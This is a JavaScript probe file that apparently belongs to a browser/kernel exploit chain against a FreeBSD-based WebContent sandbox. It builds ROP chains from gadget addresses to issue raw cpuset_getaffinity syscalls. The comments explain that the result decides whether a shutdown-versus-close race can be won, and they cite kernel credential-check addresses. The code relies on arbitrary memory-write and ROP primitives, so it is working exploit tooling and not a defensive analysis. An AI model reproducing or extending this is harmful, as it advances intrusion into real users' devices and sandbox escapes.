// probe112 — diagnostic: which CPUs may this thread/process run on?
//
// cpuset_setaffinity is credential-gated (0x80810f20 check at 0x80a4c72d),
// but reading the allowed set usually is not. If the WebContent process is
// confined to one CPU, no two-thread race (shutdown vs close) can ever win,
// and the peer-window design must be abandoned; if the mask has several bits,
// the remaining problem is scheduling placement, which is fixable.
//
// cpuset_getaffinity(level=CPU_LEVEL_WHICH(3), which=CPU_WHICH_TID(1) or
// CPU_WHICH_PID(2), id=-1 (current), setsize=32, mask).
const P112_MASKSZ = 32;

function poc_run() {
  const t = native_context.targets;
  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const maskTid = m(32);
  const maskPid = m(32);

  const calls = [];
  const raw = (qwords, tag) => calls.push({ raw: qwords, tag });

  // which = 1 (TID), id = -1
  raw(
    [
      t.pop_rax, 487,
      t.pop_rdi, 3,
      t.pop_rsi, 1,
      t.pop_rdx, -1,
      t.pop_rcx, P112_MASKSZ,
      t.pop_r8, maskTid,
      t.pop_r9, 0,
      t.syscall_wrapper,
    ],
    'tid_affinity',
  );
  // which = 2 (PID), id = -1
  raw(
    [
      t.pop_rax, 487,
      t.pop_rdi, 3,
      t.pop_rsi, 2,
      t.pop_rdx, -1,
      t.pop_rcx, P112_MASKSZ,
      t.pop_r8, maskPid,
      t.pop_r9, 0,
      t.syscall_wrapper,
    ],
    'pid_affinity',
  );
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [
    { tag: 'tid', addr: maskTid, length: 32 },
    { tag: 'pid', addr: maskPid, length: 32 },
  ];
  return calls;
}
